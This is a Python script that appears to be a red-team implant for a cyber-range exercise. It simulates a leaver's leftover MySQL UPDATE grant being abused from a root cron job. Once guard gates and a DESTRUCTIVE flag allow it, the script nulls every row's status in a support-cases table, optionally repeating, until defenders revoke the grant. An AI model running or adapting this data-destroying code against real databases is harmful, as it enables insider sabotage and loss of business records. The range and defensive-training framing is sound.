#!/usr/bin/env python3
"""mysql-abuse: the tier-6 grant-abuse implant (mysql box).

Gearhart's parting gift: his UPDATE-only grant on appdb.support_cases rewrites
the case rows. Runs as root under a per-minute cron; when the leaver-grant-abuse
clock fires (guard.fired), DESTRUCTIVE=1, and the grant still exists, it
authorises + journals via guard.disrupt("sql-update") and then sets every
row's status to NULL - the "unrenderable status". case.html renders
{{ c.status }} in a badge, so NULL shows as "None" and the case-support page
check (which expects the original status text) fails. Idempotent; with
REHITS=1 it re-does every REHIT_MIN while the grant exists.

Credentials and the db name come from abuse.env next to this script (written
by apply.sh from the same source the grant uses), so nothing is hard-coded.
"""

import os
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)          # apply.sh copies guard.py next to this file
import guard

CONFIG = os.path.join(HERE, "abuse.env")
STATE = os.path.join(HERE, "abuse-state.env")


def read_env_file(path):
    """Flat KEY=VALUE file as a dict; {} when missing/unreadable."""
    env = {}
    try:
        with open(path) as fh:
            for line in fh:
                line = line.strip()
                if line and "=" in line and not line.startswith("#"):
                    k, v = line.split("=", 1)
                    env[k.strip()] = v.strip()
    except OSError:
        pass
    return env


def read_state():
    return read_env_file(STATE)


def write_state(st):
    """Atomically rewrite the state file (tmp + rename); runs as root."""
    tmp = STATE + ".tmp"
    try:
        with open(tmp, "w") as fh:
            for k in ("FIRED", "NEXT_REHIT"):
                if st.get(k) is not None:
                    fh.write("%s=%s\n" % (k, st[k]))
        os.replace(tmp, STATE)
    except OSError:
        try:
            os.unlink(tmp)
        except OSError:
            pass


def load_gates():
    """DESTRUCTIVE/REHITS/REHIT_MIN from /etc/range-implants/guard.env."""
    g = {"DESTRUCTIVE": "0", "REHITS": "0", "REHIT_MIN": "30"}
    for k, v in read_env_file(guard.GUARD_ENV_PATH).items():
        if k in g:
            g[k] = v
    return g


def mysql(sql, cfg):
    """Run one statement through the mysql client as gearhart. (rc, stdout)."""
    cmd = ["mysql", "-u", cfg.get("user", "gearhart"),
           "-p" + cfg.get("password", ""),
           "-h", cfg.get("host", "127.0.0.1"),
           cfg.get("db", "appdb"), "-N", "-e", sql]
    try:
        r = subprocess.run(cmd, capture_output=True, text=True)
        return r.returncode, r.stdout
    except OSError:
        return 1, ""


def grant_exists(cfg):
    """True while gearhart's UPDATE grant is still in place. Dropping the user
    (access denied) or revoking UPDATE both end the abuse."""
    rc, out = mysql("SHOW GRANTS", cfg)
    return rc == 0 and "UPDATE" in out


def abuse(cfg):
    """Authorise + journal, then null every status. The guard's sql-update
    verb journals the record; the UPDATE itself is this script's action."""
    guard.disrupt("sql-update")
    mysql("UPDATE support_cases SET status = NULL", cfg)


def main():
    guard.check(dest=None, path=[STATE], root=HERE, stop_flag=guard.STOP_FLAG)
    cfg = read_env_file(CONFIG)
    if not cfg.get("password"):
        return 0                      # not configured yet (apply.sh pending)
    if not guard.fired("leaver-grant-abuse"):
        return 0
    gates = load_gates()
    if gates["DESTRUCTIVE"] != "1":
        return 0                      # gate off: the guard would refuse anyway
    if not grant_exists(cfg):
        return 0                      # Blue dropped the grant: abuse ends
    rehits = gates["REHITS"] == "1"
    try:
        rehit_min = int(gates["REHIT_MIN"])
    except ValueError:
        rehit_min = 30
    st = read_state()
    now = int(time.time())
    first = not st.get("FIRED")
    if first or (rehits and now >= int(st.get("NEXT_REHIT", 0))):
        abuse(cfg)
        st["FIRED"] = "1"
        if rehits:
            st["NEXT_REHIT"] = str(now + rehit_min * 60)
        write_state(st)
    return 0


if __name__ == "__main__":
    sys.exit(main())